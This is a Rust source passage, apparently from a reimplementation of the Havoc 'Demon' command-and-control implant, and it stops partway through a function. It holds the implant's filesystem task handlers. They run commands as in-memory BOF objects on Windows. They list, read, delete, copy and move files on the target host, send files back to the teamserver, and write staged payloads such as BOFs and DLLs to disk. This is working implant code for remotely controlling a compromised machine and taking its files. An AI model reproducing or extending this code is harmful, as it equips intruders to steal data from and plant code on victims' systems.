//! Filesystem, in-memory file staging, transfer, and package-dropped handlers.

#[cfg(not(windows))]
use std::io::Read as _;
#[cfg(not(windows))]
use std::time::UNIX_EPOCH;

use super::MEMFILE_DISK_STAGING_THRESHOLD;

/// 声明 total_size 的兜底天花板（16 GiB），见 dispatch::MAX_MEM_FILE_SIZE。
///
/// 真正的内存保护线是 dispatch 侧的流式阈值；本常量只用于拒绝异常声明，
/// 防止把磁盘写爆。单位：字节。
pub(crate) const MAX_MEM_FILE_SIZE: u64 = super::MAX_MEM_FILE_SIZE;

/// Cat 读取上限（32 MiB），超过即截断。
#[cfg(not(windows))]
const CAT_SIZE_LIMIT: u64 = 32 * 1024 * 1024;

/// 仅测试构建直接读取 `.o` 校验 COFF 头；生产构建从 master 下发的资产缓存取。
#[cfg(test)]
static FS_BOF_OBJECT: std::sync::LazyLock<Vec<u8>> =
    std::sync::LazyLock::new(|| include_bytes!("../../bofs/fs/fs.o").to_vec());

/// 用 BOF 跑一次 Fs 短回执子命令；失败直接返回错误，不再回落原生实现。
///
/// 入参与原生 `handle_fs` 完全一致（首个 u32 就是子命令号），不需要额外
/// 前置选择字段。Download / Upload 依赖 Rust 侧的内存状态，调用方已排除。
#[cfg(windows)]
fn run_fs_bof(payload: &[u8], request_id: u32) -> DispatchResult {
    use super::chunk_bof::run_once;

    let object = match super::asset::object("fs") {
        Ok(object) => object,
        Err(message) => {
            warn!(%message, "CommandFs: BOF asset unavailable");
            return error_output_response(&format!("CommandFs: BOF asset unavailable: {message}"));
        }
    };
    match run_once(&object, payload, request_id) {
        Ok(chunks) => DispatchResult::MultiRespond(
            chunks.into_iter().map(|chunk| Response::new(DemonCommand::CommandFs, chunk)).collect(),
        ),
        Err(message) => {
            warn!(%message, "CommandFs: 内联执行失败");
            error_output_response(&format!("CommandFs: 内联执行失败：{message}"))
        }
    }
}

use red_cell_common::demon::{DemonCommand, DemonFilesystemCommand};
#[cfg(not(windows))]
use tracing::debug;
use tracing::{info, warn};

use crate::download::{DOWNLOAD_MODE_OPEN, DownloadTracker};

#[cfg(not(windows))]
use super::write_bytes_le;
use super::{
    DispatchResult, MemFile, MemFileStore, Response, decode_utf16le_null, error_output_response,
    parse_bytes_le, parse_u32_le, parse_u64_le, write_u32_le, write_utf16le,
};

// ─── COMMAND_FS (15) ─────────────────────────────────────────────────────────

/// Dispatch a `CommandFs` task to the appropriate filesystem sub-handler.
///
/// Incoming payload (LE): `[subcommand: u32][subcommand-specific args…]`
pub(super) fn handle_fs(
    payload: &[u8],
    request_id: u32,
    downloads: &mut DownloadTracker,
    mem_files: &mut MemFileStore,
) -> DispatchResult {
    let mut offset = 0;
    let subcmd_raw = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandFs: failed to parse subcommand: {e}");
            return error_output_response(&format!("CommandFs: failed to parse subcommand: {e}"));
        }
    };

    let subcmd = match DemonFilesystemCommand::try_from(subcmd_raw) {
        Ok(c) => c,
        Err(_) => {
            warn!(subcmd_raw, "CommandFs: unknown subcommand");
            return error_output_response(&format!("CommandFs: unknown subcommand {subcmd_raw}"));
        }
    };

    info!(subcommand = ?subcmd, "CommandFs dispatch");

    // Download / Upload 依赖 DownloadTracker / MemFileStore 的内存状态，
    // 必须留在 Rust 侧；其余八条短回执在 Windows 只走 BOF——失败直接报错。
    // 原生实现仅保留给非 Windows 构建与单测，不编进 Windows 非测试构建。
    #[cfg(windows)]
    {
        match subcmd {
            DemonFilesystemCommand::Download => {
                handle_fs_download(subcmd_raw, &payload[offset..], request_id, downloads)
            }
            DemonFilesystemCommand::Upload => {
                handle_fs_upload(subcmd_raw, &payload[offset..], mem_files)
            }
            _ => run_fs_bof(payload, request_id),
        }
    }

    #[cfg(not(windows))]
    {
        match subcmd {
            DemonFilesystemCommand::GetPwd => handle_fs_pwd(subcmd_raw),
            DemonFilesystemCommand::Cd => handle_fs_cd(subcmd_raw, &payload[offset..]),
            DemonFilesystemCommand::Dir => handle_fs_dir(subcmd_raw, &payload[offset..]),
            DemonFilesystemCommand::Download => {
                handle_fs_download(subcmd_raw, &payload[offset..], request_id, downloads)
            }
            DemonFilesystemCommand::Upload => {
                handle_fs_upload(subcmd_raw, &payload[offset..], mem_files)
            }
            DemonFilesystemCommand::Cat => handle_fs_cat(subcmd_raw, &payload[offset..]),
            DemonFilesystemCommand::Remove => handle_fs_remove(subcmd_raw, &payload[offset..]),
            DemonFilesystemCommand::Mkdir => handle_fs_mkdir(subcmd_raw, &payload[offset..]),
            DemonFilesystemCommand::Copy => handle_fs_copy(subcmd_raw, &payload[offset..]),
            DemonFilesystemCommand::Move => handle_fs_move(subcmd_raw, &payload[offset..]),
        }
    }
}

/// `COMMAND_FS / GetPwd (9)` — return the current working directory.
///
/// Outgoing payload (LE): `[9: u32][path: bytes (UTF-16LE null-terminated)]`
#[cfg(not(windows))]
fn handle_fs_pwd(subcmd_raw: u32) -> DispatchResult {
    let path = match std::env::current_dir() {
        Ok(p) => p.display().to_string(),
        Err(e) => {
            warn!("GetPwd: current_dir failed: {e}");
            return error_output_response(&format!("GetPwd failed: {e}"));
        }
    };

    info!(path = %path, "GetPwd");

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_utf16le(&mut out, &path);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

/// `COMMAND_FS / Cd (4)` — change the working directory.
///
/// Incoming args (LE): `[path: bytes (UTF-16LE)]`
/// Outgoing payload (LE): `[4: u32][path: bytes (UTF-16LE null-terminated)]`
#[cfg(not(windows))]
fn handle_fs_cd(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;
    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Cd: failed to parse path: {e}");
            return error_output_response(&format!("Cd: failed to parse path: {e}"));
        }
    };

    let path_str = decode_utf16le_null(&path_bytes);
    info!(path = %path_str, "Cd");

    if let Err(e) = std::env::set_current_dir(&path_str) {
        warn!("Cd: set_current_dir({path_str:?}) failed: {e}");
        return error_output_response(&format!("Cd failed for {path_str}: {e}"));
    }

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_utf16le(&mut out, &path_str);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

/// `COMMAND_FS / Dir (1)` — list a directory.
///
/// Incoming args (LE) — mirrors Demon C agent parse order:
/// ```text
/// [file_explorer: u32][path: bytes][subdirs: u32][files_only: u32]
/// [dirs_only: u32][list_only: u32]
/// [starts: bytes][contains: bytes][ends: bytes]
/// ```
///
/// Outgoing payload (LE):
/// ```text
/// [subcmd: u32][file_explorer: u32][list_only: u32][path: bytes][success: u32]
/// per dir group:
///   [path: bytes][num_files: u32][num_dirs: u32]
///   (if !list_only) [total_size: u64]
///   per entry:
///     [name: bytes]
///     (if !list_only) [is_dir: u32][size: u64][day][month][year][min][hour]
/// ```
#[cfg(not(windows))]
fn handle_fs_dir(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;

    // Parse the full request payload (matches Demon C agent parse order).
    let file_explorer = parse_u32_le(rest, &mut offset).unwrap_or(0) != 0;

    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Dir: failed to parse path: {e}");
            return error_output_response(&format!("Dir: failed to parse path: {e}"));
        }
    };

    let _subdirs = parse_u32_le(rest, &mut offset).unwrap_or(0) != 0;
    let files_only = parse_u32_le(rest, &mut offset).unwrap_or(0) != 0;
    let dirs_only = parse_u32_le(rest, &mut offset).unwrap_or(0) != 0;
    let list_only = parse_u32_le(rest, &mut offset).unwrap_or(0) != 0;

    // Name-filter strings (empty = no filter).
    let starts_filter =
        parse_bytes_le(rest, &mut offset).map(|b| decode_utf16le_null(&b)).unwrap_or_default();
    let contains_filter =
        parse_bytes_le(rest, &mut offset).map(|b| decode_utf16le_null(&b)).unwrap_or_default();
    let ends_filter =
        parse_bytes_le(rest, &mut offset).map(|b| decode_utf16le_null(&b)).unwrap_or_default();

    let raw_path = decode_utf16le_null(&path_bytes);

    // Resolve actual directory path (strip trailing wildcard/dot).
    let dir_path = if raw_path.is_empty() || raw_path == "." || raw_path.starts_with(".\\") {
        match std::env::current_dir() {
            Ok(p) => p.display().to_string(),
            Err(e) => {
                warn!("Dir: current_dir failed: {e}");
                return error_output_response(&format!(
                    "Dir failed: cannot resolve current directory: {e}"
                ));
            }
        }
    } else {
        raw_path.trim_end_matches('*').trim_end_matches('/').trim_end_matches('\\').to_string()
    };

    let entries = match std::fs::read_dir(&dir_path) {
        Ok(e) => e,
        Err(e) => {
            warn!(path = %dir_path, "Dir: read_dir failed: {e}");
            return error_output_response(&format!("Dir failed for {dir_path}: {e}"));
        }
    };

    // Collect entries with metadata and timestamps.
    // Each entry: (name, is_dir, size, day, month, year, minute, hour)
    let mut files: Vec<(String, bool, u64, u32, u32, u32, u32, u32)> = Vec::new();
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        let meta = entry.metadata().ok();
        let is_dir = meta.as_ref().is_some_and(|m| m.is_dir());
        let size = meta.as_ref().map_or(0, |m| m.len());

        // Apply files_only / dirs_only filter.
        if files_only && is_dir {
            continue;
        }
        if dirs_only && !is_dir {
            continue;
        }

        // Apply name filters.
        let name_lower = name.to_ascii_lowercase();
        if !starts_filter.is_empty() && !name_lower.starts_with(&starts_filter.to_ascii_lowercase())
        {
            continue;
        }
        if !contains_filter.is_empty()
            && !name_lower.contains(&contains_filter.to_ascii_lowercase())
        {
            continue;
        }
        if !ends_filter.is_empty() && !name_lower.ends_with(&ends_filter.to_ascii_lowercase()) {
            continue;
        }

        // Derive modification timestamps from real file metadata.
        let (day, month, year, minute, hour) = meta
            .as_ref()
            .and_then(|m| m.modified().ok())
            .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
            .map(|d| unix_secs_to_ymd_hm(d.as_secs()))
            .unwrap_or((1, 1, 1970, 0, 0));

        files.push((name, is_dir, size, day, month, year, minute, hour));
    }

    let num_files = files.iter().filter(|(_, d, ..)| !d).count() as u32;
    let num_dirs = files.iter().filter(|(_, d, ..)| *d).count() as u32;
    let total_size: u64 = files.iter().filter(|(_, d, ..)| !d).map(|(_, _, s, ..)| *s).sum();

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_u32_le(&mut out, u32::from(file_explorer));
    write_u32_le(&mut out, u32::from(list_only));
    write_utf16le(&mut out, &dir_path);
    write_u32_le(&mut out, 1); // success

    // Single directory group.
    write_utf16le(&mut out, &dir_path);
    write_u32_le(&mut out, num_files);
    write_u32_le(&mut out, num_dirs);
    if !list_only {
        out.extend_from_slice(&total_size.to_le_bytes());
    }

    for (name, is_dir, size, day, month, year, minute, hour) in &files {
        write_utf16le(&mut out, name);
        if !list_only {
            write_u32_le(&mut out, u32::from(*is_dir));
            out.extend_from_slice(&size.to_le_bytes());
            write_u32_le(&mut out, *day);
            write_u32_le(&mut out, *month);
            write_u32_le(&mut out, *year);
            write_u32_le(&mut out, *minute);
            write_u32_le(&mut out, *hour);
        }
    }

    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

/// Convert a UNIX timestamp (seconds since epoch) to `(day, month, year, minute, hour)`.
///
/// Uses Howard Hinnant's civil-from-days algorithm for the date part.
#[cfg(any(not(windows), test))]
pub(super) fn unix_secs_to_ymd_hm(secs: u64) -> (u32, u32, u32, u32, u32) {
    // Days since 1970-01-01 shifted to the civil epoch (Mar 1, year 0).
    let z = (secs / 86400) as i64 + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64; // day of era [0, 146096]
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146_096) / 365; // year of era [0, 399]
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100); // day of year [0, 365]
    let mp = (5 * doy + 2) / 153; // month of year [0, 11]
    let d = doy - (153 * mp + 2) / 5 + 1; // day [1, 31]
    let m = if mp < 10 { mp + 3 } else { mp - 9 }; // month [1, 12]
    let y = if m <= 2 { y + 1 } else { y }; // adjust year for Jan/Feb
    let hour = (secs % 86400 / 3600) as u32;
    let minute = (secs % 3600 / 60) as u32;
    (d as u32, m as u32, y as u32, minute, hour)
}

// ─── COMMAND_FS / Download (2) ──────────────────────────────────────────────

/// `COMMAND_FS / Download (2)` — initiate a file download from the target.
///
/// Opens the requested file, registers it in the [`DownloadTracker`], and
/// returns the OPEN header packet. Subsequent chunks are pushed by the main
/// agent loop via [`DownloadTracker::push_chunks`].
///
/// Incoming args (LE): `[file_path: bytes (UTF-16LE)]`
///
/// Outgoing payload (LE):
/// ```text
/// [subcmd=2: u32][mode=OPEN: u32][file_id: u32][file_size: u64][file_path: wstring]
/// ```
///
/// 字段一律小端：teamserver 的 ECDH 回调由 `CallbackParser` 按小端解析，
/// 只有外层信封（command_id/request_id/payload_len）保留大端。
pub(super) fn handle_fs_download(
    subcmd_raw: u32,
    rest: &[u8],
    request_id: u32,
    downloads: &mut DownloadTracker,
) -> DispatchResult {
    let mut offset = 0;
    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("FsDownload: failed to parse path: {e}");
            return error_output_response(&format!("Download: failed to parse path: {e}"));
        }
    };
    let path_str = decode_utf16le_null(&path_bytes);
    info!(path = %path_str, "FsDownload: opening file");

    // Resolve to an absolute path so the teamserver sees the full name.
    let resolved = match std::fs::canonicalize(&path_str) {
        Ok(p) => p.display().to_string(),
        Err(_) => path_str.clone(),
    };

    let file = match std::fs::File::open(&path_str) {
        Ok(f) => f,
        Err(e) => {
            warn!(path = %path_str, error = %e, "FsDownload: open failed");
            return error_output_response(&format!("Download failed for {path_str}: {e}"));
        }
    };

    let file_size = match file.metadata() {
        Ok(m) => m.len(),
        Err(e) => {
            warn!(path = %path_str, error = %e, "FsDownload: metadata failed");
            return error_output_response(&format!(
                "Download failed for {path_str}: cannot read file metadata: {e}"
            ));
        }
    };

    let file_id = downloads.add(file, request_id, file_size);

    // OPEN 头按小端编码，与 teamserver 的 ECDH `CallbackParser` 读取约定一致。
    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_u32_le(&mut out, DOWNLOAD_MODE_OPEN);
    write_u32_le(&mut out, file_id);
    out.extend_from_slice(&file_size.to_le_bytes()); // int64 LE
    write_utf16le(&mut out, &resolved);

    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_FS / Upload (3) ────────────────────────────────────────────────

/// `COMMAND_FS / Upload (3)` — write a file to disk from a staged MemFile.
///
/// The teamserver streams file content into a MemFile via `CommandMemFile`
/// chunks, then sends a `CommandFs / Upload` referencing that MemFile by ID.
///
/// Incoming args (LE): `[file_path: bytes (UTF-16LE)][mem_file_id: u32]`
///
/// Outgoing payload (LE): `[subcmd=3: u32][file_size: u32][file_path: wstring]`
pub(super) fn handle_fs_upload(
    subcmd_raw: u32,
    rest: &[u8],
    mem_files: &mut MemFileStore,
) -> DispatchResult {
    let mut offset = 0;
    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("FsUpload: failed to parse path: {e}");
            return error_output_response(&format!("Upload: failed to parse path: {e}"));
        }
    };
    let path_str = decode_utf16le_null(&path_bytes);

    let mem_file_id = match parse_u32_le(rest, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!(path = %path_str, "FsUpload: failed to parse memfile id: {e}");
            return error_output_response(&format!(
                "Upload failed for {path_str}: invalid memfile id: {e}"
            ));
        }
    };

    // 先取出条目再判断完整性：磁盘后端只持有临时文件路径，取出动作不会
    // 把整份内容搬进内存，因此大文件也不会放大内存占用。
    let Some(mem_file) = mem_files.remove(&mem_file_id) else {
        warn!(path = %path_str, mem_file_id, "FsUpload: memfile not found");
        return error_output_response(&format!(
            "Upload failed for {path_str}: memfile {mem_file_id} not found"
        ));
    };

    if !mem_file.is_complete() {
        warn!(
            path = %path_str,
            mem_file_id,
            expected = mem_file.expected_size(),
            actual = mem_file.len(),
            "FsUpload: memfile incomplete"
        );
        return error_output_response(&format!(
            "Upload failed for {path_str}: memfile {mem_file_id} incomplete ({} of {} bytes)",
            mem_file.len(),
            mem_file.expected_size()
        ));
    }

    let staged_on_disk = mem_file.is_on_disk();
    let staged_size = mem_file.expected_size();
    info!(
        path = %path_str,
        size = staged_size,
        on_disk = staged_on_disk,
        "FsUpload: writing file"
    );

    // 磁盘后端走 rename 原子落位；内存后端保持整体写盘的老行为。
    if let Err(e) = mem_file.finish_to_path(std::path::Path::new(&path_str)) {
        warn!(path = %path_str, error = %e, "FsUpload: write failed");
        return error_output_response(&format!("Upload failed for {path_str}: {e}"));
    }

    #[allow(clippy::cast_possible_truncation)]
    let file_size = staged_size as u32;

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_u32_le(&mut out, file_size);
    write_utf16le(&mut out, &path_str);

    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_FS / Cat (10) ──────────────────────────────────────────────────

/// `COMMAND_FS / Cat (10)` — read a file and return its contents.
///
/// Incoming args (LE): `[file_path: bytes (UTF-16LE)]`
///
/// Outgoing payload (LE):
/// `[10: u32][path: utf16le][success=1: u32][contents: length-prefixed bytes]`
///
/// Files larger than [`CAT_SIZE_LIMIT`] are truncated with a notice appended.
#[cfg(not(windows))]
fn handle_fs_cat(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;
    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Cat: failed to parse path: {e}");
            return error_output_response(&format!("Cat: failed to parse path: {e}"));
        }
    };
    let path_str = decode_utf16le_null(&path_bytes);

    let mut file = match std::fs::File::open(&path_str) {
        Ok(f) => f,
        Err(e) => {
            warn!(path = %path_str, "Cat: open failed: {e}");
            return error_output_response(&format!("Cat failed for {path_str}: {e}"));
        }
    };

    let file_len = file.metadata().map(|m| m.len()).unwrap_or(CAT_SIZE_LIMIT + 1);
    let mut contents = Vec::new();
    if let Err(e) = file.by_ref().take(CAT_SIZE_LIMIT).read_to_end(&mut contents) {
        warn!(path = %path_str, "Cat: read failed: {e}");
        return error_output_response(&format!("Cat failed for {path_str}: read error: {e}"));
    }

    if file_len > CAT_SIZE_LIMIT {
        let note = format!(
            "\n[truncated: file is {} bytes, only first {} bytes shown]",
            file_len, CAT_SIZE_LIMIT
        );
        contents.extend_from_slice(note.as_bytes());
    }

    info!(path = %path_str, bytes = contents.len(), "Cat");

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_utf16le(&mut out, &path_str);
    write_u32_le(&mut out, 1); // success
    write_bytes_le(&mut out, &contents);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_FS / Remove (5) ────────────────────────────────────────────────

/// `COMMAND_FS / Remove (5)` — delete a file or directory.
///
/// Incoming args (LE): `[path: bytes (UTF-16LE)]`
///
/// Outgoing payload (LE): `[5: u32][is_dir: u32][path: utf16le]`
#[cfg(not(windows))]
fn handle_fs_remove(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;
    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Remove: failed to parse path: {e}");
            return error_output_response(&format!("Remove: failed to parse path: {e}"));
        }
    };
    let path_str = decode_utf16le_null(&path_bytes);
    let path = std::path::Path::new(&path_str);
    let is_dir = path.is_dir();

    let result = if is_dir { std::fs::remove_dir(path) } else { std::fs::remove_file(path) };

    if let Err(e) = result {
        warn!(path = %path_str, "Remove: failed: {e}");
        return error_output_response(&format!("Remove failed for {path_str}: {e}"));
    }

    info!(path = %path_str, is_dir, "Remove");

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_u32_le(&mut out, u32::from(is_dir));
    write_utf16le(&mut out, &path_str);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_FS / Mkdir (6) ─────────────────────────────────────────────────

/// `COMMAND_FS / Mkdir (6)` — create a directory (and parents).
///
/// Incoming args (LE): `[path: bytes (UTF-16LE)]`
///
/// Outgoing payload (LE): `[6: u32][path: utf16le]`
#[cfg(not(windows))]
fn handle_fs_mkdir(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;
    let path_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Mkdir: failed to parse path: {e}");
            return error_output_response(&format!("Mkdir: failed to parse path: {e}"));
        }
    };
    let path_str = decode_utf16le_null(&path_bytes);

    if let Err(e) = std::fs::create_dir_all(&path_str) {
        warn!(path = %path_str, "Mkdir: create_dir_all failed: {e}");
        return error_output_response(&format!("Mkdir failed for {path_str}: {e}"));
    }

    info!(path = %path_str, "Mkdir");

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_utf16le(&mut out, &path_str);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_FS / Copy (7) ──────────────────────────────────────────────────

/// `COMMAND_FS / Copy (7)` — copy a file.
///
/// Incoming args (LE): `[from: bytes (UTF-16LE)][to: bytes (UTF-16LE)]`
///
/// Outgoing payload (LE): `[7: u32][success=1: u32][from: utf16le][to: utf16le]`
#[cfg(not(windows))]
fn handle_fs_copy(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;
    let from_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Copy: failed to parse from-path: {e}");
            return error_output_response(&format!("Copy: failed to parse from-path: {e}"));
        }
    };
    let to_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Copy: failed to parse to-path: {e}");
            return error_output_response(&format!("Copy: failed to parse to-path: {e}"));
        }
    };
    let from_str = decode_utf16le_null(&from_bytes);
    let to_str = decode_utf16le_null(&to_bytes);

    if let Err(e) = std::fs::copy(&from_str, &to_str) {
        warn!(from = %from_str, to = %to_str, "Copy: failed: {e}");
        return error_output_response(&format!("Copy failed from {from_str} to {to_str}: {e}"));
    }

    info!(from = %from_str, to = %to_str, "Copy");

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_u32_le(&mut out, 1); // success
    write_utf16le(&mut out, &from_str);
    write_utf16le(&mut out, &to_str);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_FS / Move (8) ──────────────────────────────────────────────────

/// `COMMAND_FS / Move (8)` — move (rename) a file or directory.
///
/// Incoming args (LE): `[from: bytes (UTF-16LE)][to: bytes (UTF-16LE)]`
///
/// Outgoing payload (LE): `[8: u32][success=1: u32][from: utf16le][to: utf16le]`
#[cfg(not(windows))]
fn handle_fs_move(subcmd_raw: u32, rest: &[u8]) -> DispatchResult {
    let mut offset = 0;
    let from_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Move: failed to parse from-path: {e}");
            return error_output_response(&format!("Move: failed to parse from-path: {e}"));
        }
    };
    let to_bytes = match parse_bytes_le(rest, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("Move: failed to parse to-path: {e}");
            return error_output_response(&format!("Move: failed to parse to-path: {e}"));
        }
    };
    let from_str = decode_utf16le_null(&from_bytes);
    let to_str = decode_utf16le_null(&to_bytes);

    if let Err(e) = std::fs::rename(&from_str, &to_str) {
        warn!(from = %from_str, to = %to_str, "Move: failed: {e}");
        return error_output_response(&format!("Move failed from {from_str} to {to_str}: {e}"));
    }

    info!(from = %from_str, to = %to_str, "Move");

    let mut out = Vec::new();
    write_u32_le(&mut out, subcmd_raw);
    write_u32_le(&mut out, 1); // success
    write_utf16le(&mut out, &from_str);
    write_utf16le(&mut out, &to_str);
    DispatchResult::Respond(Response::new(DemonCommand::CommandFs, out))
}

// ─── COMMAND_MEMFILE (2560) ─────────────────────────────────────────────────

/// Handle a `CommandMemFile` task: accumulate a file chunk into the in-memory
/// staging area.
///
/// The teamserver splits large payloads (BOFs, DLLs, etc.) into chunks and
/// sends each as a separate `CommandMemFile` packet with the same `mem_file_id`
/// and `total_size`.  Each chunk is appended; once the accumulated length equals
/// `total_size` the file is ready for consumption by `CommandFs/Upload` or
/// similar commands.
///
/// Incoming payload (LE): `[mem_file_id: u32][total_size: u64][chunk: bytes]`
///
/// Outgoing payload (BE): `[mem_file_id: u32][success: u32 (bool)]`
pub(super) fn handle_memfile(
    payload: &[u8],
    request_id: u32,
    mem_files: &mut MemFileStore,
) -> DispatchResult {
    let mut offset = 0;

    let mem_file_id = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("MemFile: failed to parse mem_file_id: {e}");
            return DispatchResult::Ignore;
        }
    };

    let total_size_raw = match parse_u64_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!(mem_file_id, "MemFile: failed to parse total_size: {e}");
            return memfile_ack(mem_file_id, request_id, false);
        }
    };

    if total_size_raw > MAX_MEM_FILE_SIZE {
        warn!(
            mem_file_id,
            total_size = total_size_raw,
            max = MAX_MEM_FILE_SIZE,
            "MemFile: total_size exceeds maximum — rejecting"
        );
        return memfile_ack(mem_file_id, request_id, false);
    }

    let total_size = match usize::try_from(total_size_raw) {
        Ok(v) => v,
        Err(_) => {
            warn!(
                mem_file_id,
                total_size = total_size_raw,
                max = MAX_MEM_FILE_SIZE,
                "MemFile: total_size 超出本平台 usize 范围 — 拒绝"
            );
            return memfile_ack(mem_file_id, request_id, false);
        }
    };

    let chunk = match parse_bytes_le(payload, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!(mem_file_id, "MemFile: failed to parse chunk: {e}");
            return memfile_ack(mem_file_id, request_id, false);
        }
    };

    // 新建内存态条目之前检查累计上限，防止大量小 MemFile 并发/遗弃时撑爆内存。
    if !mem_files.contains_key(&mem_file_id) && total_size <= MEMFILE_DISK_STAGING_THRESHOLD {
        let in_memory_total: usize = mem_files
            .values()
            .filter(|file| !file.is_on_disk())
            .map(super::MemFile::expected_size)
            .sum();
        if in_memory_total.saturating_add(total_size) > super::MAX_MEMFILE_MEMORY_TOTAL {
            warn!(
                mem_file_id,
                total_size,
                in_memory_total,
                max = super::MAX_MEMFILE_MEMORY_TOTAL,
                "MemFile: 内存态暂存总量超过上限 — 拒绝"
            );
            return memfile_ack(mem_file_id, request_id, false);
        }
    }

    // 后端在首个分块到达时按声明大小选定：小文件进内存，大文件落临时文件。
    // 建不出临时文件时 MemFile::new 返回 None，这里退化成 0 长度内存条目，
    // 紧随其后的 append 会因为长度不匹配而回 nack，不会写坏任何数据。
    let entry = mem_files.entry(mem_file_id).or_insert_with(|| {
        MemFile::new(total_size).unwrap_or_else(|| MemFile::from_memory(total_size, Vec::new()))
    });

    // 声明大小与首包不一致，或已超出声明值：判为异常，回 nack。
    if entry.expected_size() != total_size || entry.len() > total_size {
        warn!(
            mem_file_id,
            expected = entry.expected_size(),
            declared = total_size,
            accumulated = entry.len(),
            "MemFile: size mismatch or overflow"
        );
        return memfile_ack(mem_file_id, request_id, false);
    }

    if let Err(e) = entry.append(&chunk) {
        // 写盘失败（磁盘满等）：丢掉条目并回 nack，避免留下半截临时文件。
        warn!(mem_file_id, error = %e, "MemFile: 写暂存文件失败，丢弃条目");
        mem_files.remove(&mem_file_id);
        return memfile_ack(mem_file_id, request_id, false);
    }

    info!(
        mem_file_id,
        chunk_len = chunk.len(),
        accumulated = entry.len(),
        total = total_size,
        on_disk = entry.is_on_disk(),
        "MemFile: chunk received"
    );

    memfile_ack(mem_file_id, request_id, true)
}

/// Build a `CommandMemFile` acknowledgement response.
///
/// Payload (LE): `[mem_file_id: u32][success: u32 (1 = true, 0 = false)]`
fn memfile_ack(mem_file_id: u32, request_id: u32, success: bool) -> DispatchResult {
    let mut out = Vec::new();
    write_u32_le(&mut out, mem_file_id);
    write_u32_le(&mut out, u32::from(success));
    DispatchResult::Respond(Response {
        command_id: u32::from(DemonCommand::CommandMemFile),
        request_id,
        payload: out,
    })
}

// ─── COMMAND_PACKAGE_DROPPED (2570) ─────────────────────────────────────────

/// Handle `CommandPackageDropped` (ID 2570): a previously queued packet was
/// dropped (e.g. exceeded the SMB pipe buffer limit).
///
/// Incoming payload (LE): `[dropped_package_length: u32][max_length: u32]`
///
/// The handler cleans up any in-flight state associated with the request:
/// downloads whose `request_id` matches are marked for removal, and any
/// partially-staged mem-files with the same ID are discarded.  No response
/// packet is generated — this mirrors the original Havoc behaviour where
/// `RequestCompleted` is deliberately *not* called so the teamserver can
/// still receive subsequent dropped-package notifications for the same
/// request.
pub(super) fn handle_package_dropped(
    payload: &[u8],
    request_id: u32,
    downloads: &mut DownloadTracker,
    mem_files: &mut MemFileStore,
) -> DispatchResult {
    let mut offset = 0;

    let dropped_length = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandPackageDropped: failed to parse dropped_length: {e}");
            return DispatchResult::Ignore;
        }
    };

    let max_length = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandPackageDropped: failed to parse max_length: {e}");
            return DispatchResult::Ignore;
        }
    };

    warn!(request_id, dropped_length, max_length, "package dropped — cleaning up in-flight state");

    // Mark any active downloads associated with this request for removal.
    let removed_downloads = downloads.mark_removed_by_request_id(request_id);
    if removed_downloads > 0 {
        info!(request_id, removed_downloads, "marked downloads for removal after package drop");
